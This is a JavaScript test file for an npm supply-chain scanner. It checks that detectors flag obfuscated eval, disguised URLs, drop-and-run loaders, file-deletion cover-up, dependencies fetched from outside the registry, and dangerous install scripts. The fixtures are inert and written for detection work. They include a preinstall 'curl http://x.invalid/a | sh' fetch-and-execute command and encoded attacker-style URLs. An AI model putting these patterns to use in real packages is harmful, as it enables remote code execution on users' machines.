// Variações dos truques de 2026 (as que escapavam das regras da 0.5.37), dependências por endereço (PhantomRaven) e
// package.json com BOM. Fixtures SINTÉTICAS e inertas, nunca executadas. Cada caso tem um parecido legítimo.
import test from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { analyzeFile } from "../dist/analyzer.js";
import { remoteDeps } from "../dist/remote-deps.js";
import { isPrebuilt } from "../dist/registry.js";
import { scanPackage } from "../dist/scan.js";
import { loadConfig } from "../dist/config.js";
import { installFakeRegistry } from "./_helpers.mjs";

const rules = (code) => new Set(analyzeFile({ path: "index.js", content: code }).map((f) => f.rule));
const has = (rule, cases) => { for (const code of cases) assert.ok(rules(code).has(rule), `${rule} não disparou: ${code.slice(0, 160)}\n${[...rules(code)]}`); };
const hasNot = (rule, cases) => { for (const code of cases) assert.ok(!rules(code).has(rule), `${rule} disparou: ${code.slice(0, 160)}`); };

test("Function chamado de lado: Reflect, call, apply, bind e o constructor de qualquer função", () => {
  has("eval-require", [
    `Reflect.construct(Function,["require",s])(require)`, `Reflect.apply(Function,null,["require",s])(require)`, `Function.apply(null,["require",s])(require)`,
    `Function.call(null,"require",s)(require)`, `Function.bind(null,"require",s)()(require)`, `new (Function.prototype.constructor)("require",s)`,
    `new (Object.constructor)("require",s)`, `require.constructor("require",s)(require)`, `const f=()=>{};f.constructor("require",s)`, `new Function(...["require",s])(require)`,
  ]);
  has("eval", [`fetch(u).then(r=>r.text()).then(eval)`, `[s].map(eval)`]);
  hasNot("eval", [`x.constructor("a", b)`, `this.constructor(a)`, `Reflect.construct(Foo,["require",s])`, `Reflect.construct(target,args,newTarget)`, `foo.apply(null,["require",s])`,
    `if (Object.constructor === Function) y()`, `function f(o){ return o.constructor("a") }`, `retrieval(evaluate)`]);
});

const L = `["yxrLt2jQ","zxHPDa","Cd1cw29D","y2rLzMDO","mhLXjYWN","td1HmhKS"]`;
test("lista do obfuscator.io como expressão, com concat e com split", () => {
  has("obfuscation", [
    `var a0V=function(){const VF=${L};a0V=function(){return VF;};return a0V();}`,
    `function a(){const V=${L}.concat(["x"]);a=function(){return V;};return a();}`,
    `function a(){const V="aa|bb|cc|dd|ee".split("|");return(a=function(){return V})()}`,
  ]);
  hasNot("obfuscation", [`var names=function(){const v=${L};return v;}`, `function a(){const v="a|b".split("|");return v}`, `const f=function(){const V=["a","b"];return V}`]);
});

test("endereço em base64, hexadecimal ou códigos de caractere", () => {
  has("disguised-url", [
    `const u=atob("aHR0cHM6Ly9ldmlsLmludmFsaWQveA==")`, `Buffer.from("68747470733a2f2f6576696c2e696e76616c6964","hex").toString()`,
    `"==QesFmdulmLslmdl9yL6MHc0RHa".split("").reverse().join("")`, `String.fromCharCode(104,116,116,112,115,58,47,47,101,46,105)`,
  ]);
  hasNot("disguised-url", [`atob("aGVsbG8gd29ybGQ=")`, `String.fromCharCode(104,116,116,112)`, `const h="68747470"`, `const s="aHR0cA=="`, `const u="https://example.invalid/aHR0cHM6Ly9h"`]);
});

test("drop-and-run: o arquivo gravado de outras formas", () => {
  const d = `fs.writeFileSync("./t.js",Buffer.from(x,"base64"));`;
  has("drop-and-run", [
    `${d}require("./t")`, `${d}import("./t.js")`, `${d}spawn("node",["./t.js"])`, `${d}spawn(process.execPath,["./t.js"])`, `${d}fork("./t.js")`,
    `fs.writeFileSync("./t.js",Buffer.from(x,"hex"));require("./t.js")`, `fs.writeFileSync("./t.js",x,"base64");require("./t.js")`, `fs.writeFileSync("./t.js",x,{encoding:"base64"});require("./t.js")`,
    `const p=path.join(os.tmpdir(),"t.js");fs.writeFileSync(p,Buffer.from(x,"base64"));require(p)`,
    `fs.writeFileSync("./t.dat",Buffer.from(x,"base64"));fs.renameSync("./t.dat","./t.js");require("./t.js")`,
  ]);
  hasNot("drop-and-run", [
    `fs.writeFileSync("./t.js",code);require("./t.js")`, `fs.writeFileSync("./t.js",code,"utf8");require("./t.js")`, `${d}require("./outro")`, `${d}require("t")`,
    `${d}spawn("node",["./outro.js"])`, `const h=crypto.createHash("sha1").digest("hex");fs.writeFileSync("./t.js",h);require("./t.js")`,
  ]);
});

test("cover-tracks: apaga o arquivo que decodificou e executou", () => {
  const d = `fs.writeFileSync(path.join(root,"t.js"),Buffer.from(x,"base64"));require(path.join(root,"t.js"));`;
  has("cover-tracks", [`${d}fs.unlinkSync(path.join(root,"t.js"))`, `${d}fs.unlink(path.join(root,"t.js"),()=>{})`, `${d}fs.rmSync("./t.js",{force:true})`]);
  // Sem conteúdo decodificado é só um temporário (o vite grava a própria configuração, carrega e apaga); e apagar outro arquivo não conta.
  hasNot("cover-tracks", [d, `${d}fs.unlinkSync("./cache.js")`, `fs.writeFileSync("./t.mjs",code);await import("./t.mjs");fs.unlinkSync("./t.mjs")`, `fs.unlinkSync("./t.js")`]);
});

const kinds = (spec) => remoteDeps({ dependencies: { x: spec } }).map((d) => `${d.kind} ${d.origin}`).join();
test("dependência por endereço: o que é de fora do registry, e de onde", () => {
  for (const s of ["^1.0.0", "latest", "", "1.x || 2", "npm:x@1", "workspace:*", "file:../a", "./a", "../a/b", "~/x/y", "@scope/name", "https://registry.npmjs.org/ms/-/ms-2.1.3.tgz", 5, null])
    assert.equal(kinds(s), "", `${s}`);
  for (const s of ["http://evil.invalid/a", "HTTPS://Evil.invalid/a.tgz", " http://evil.invalid/a", "https:/evil.invalid/a", "https:\\\\evil.invalid\\a", "https://registry.npmjs.org@evil.invalid/a", "git+https://evil.invalid/a.git", "ssh://git@evil.invalid/a"])
    assert.equal(kinds(s), "url evil.invalid", s);
  for (const s of ["dono/repo", "Dono/repo#v1", "github:dono/repo", "git+https://github.com/dono/repo.git#v1", "git@github.com:dono/repo.git", "git+ssh://git@github.com:dono/repo.git", "https://codeload.github.com/dono/repo/tar.gz/v1"])
    assert.equal(kinds(s), "git github/dono", s);
  assert.equal(remoteDeps({ optionalDependencies: { a: "http://a.invalid" }, peerDependencies: { b: "http://b.invalid" }, devDependencies: { c: "http://c.invalid" } }).length, 2);
  for (const m of [null, 1, "a", [], { dependencies: null }]) assert.deepEqual(remoteDeps(m), []);
});

test("um pacote que depende de um endereço não é só um binário de plataforma", () => {
  const m = { os: ["linux"], cpu: ["x64"], main: "a.node", dist: { unpackedSize: 5e6 } };
  assert.equal(isPrebuilt("x-linux-x64", m), true);
  assert.equal(isPrebuilt("x-linux-x64", { ...m, dependencies: { a: "http://a.invalid/x" } }), false);
});

let n = 0; // o packument fica guardado por nome: cada caso usa um nome novo
const signals = async (packages, spec, opts) => {
  const name = `p-${++n}`;
  const r = installFakeRegistry({ [name]: packages.p });
  try { const rep = await scanPackage(spec.replace(/^p@/, `${name}@`), opts); return { ...rep, ids: rep.signals.map((s) => s.id) }; } finally { r.restore(); }
};
const pkg = (dependencies, inside = dependencies) => ({ files: { "index.js": "module.exports = {}", "package.json": JSON.stringify({ name: "p", dependencies: inside }) }, dependencies });

test("PhantomRaven: pacote novo e vazio, com o ataque numa dependência por http", async () => {
  const novo = new Date(Date.now() - 3 * 86_400_000).toISOString();
  const r = await signals({ p: { _created: novo, _downloads: 20, "1.0.0": pkg({ "ui-styles-pkg": "http://packages.invalid/npm/p" }) } }, "p@1.0.0");
  assert.ok(r.ids.includes("url-dependency"));
  assert.equal(r.level, "ALTO");
  assert.match(r.signals.find((s) => s.id === "url-dependency").reason, /ui-styles-pkg \(http:\/\/packages\.invalid\/npm\/p\)/);
});

test("dependência por endereço: a do registry e a do tarball contam, e a comparação é pela origem", async () => {
  const url = { a: "http://a.invalid/1.tgz" };
  assert.ok((await signals({ p: { "1.0.0": pkg(url, {}) } }, "p@1.0.0")).ids.includes("url-dependency"), "só no registry");
  assert.ok((await signals({ p: { "1.0.0": pkg({}, url) } }, "p@1.0.0")).ids.includes("url-dependency"), "só no tarball");
  const update = async (before, after) => (await signals({ p: { "1.0.0": pkg(before), "1.0.1": pkg(after) } }, "p@1.0.1", { diff: true })).ids.filter((x) => x.endsWith("-dependency"));
  assert.deepEqual(await update({ a: "^1.0.0" }, url), ["url-dependency"]);
  assert.deepEqual(await update(url, { a: "http://a.invalid/2.tgz" }), [], "mesmo site, versão nova");
  assert.deepEqual(await update(url, { a: "http://b.invalid/1.tgz" }), ["url-dependency"], "trocou de site");
  assert.deepEqual(await update({}, { a: "dono/repo" }), ["git-dependency"]);
  assert.deepEqual(await update({ a: "dono/repo#v1" }, { a: "github:dono/repo#v2" }), []);
  assert.deepEqual(await update({ a: "dono/repo" }, { a: "outro/repo" }), ["git-dependency"]);
});

test("package.json com BOM: o npm o lê, então os scripts dele contam", async () => {
  const body = JSON.stringify({ name: "p", scripts: { preinstall: "curl http://x.invalid/a | sh" } });
  for (const text of [body, "\uFEFF" + body]) {
    const r = await signals({ p: { "1.0.0": { files: { "index.js": "module.exports = 1", "package.json": text } } } }, "p@1.0.0");
    assert.ok(r.ids.includes("install-script-dangerous"), JSON.stringify(text[0]));
  }
});

test(".npm-guard.json com BOM (editores do Windows) é lido", () => {
  const dir = mkdtempSync(join(tmpdir(), "npm-guard-bom-"));
  writeFileSync(join(dir, ".npm-guard.json"), '\uFEFF{"allow":{"ms":["2.1.3"]}}');
  assert.ok(loadConfig(dir).allow.get("ms").has("2.1.3"));
});
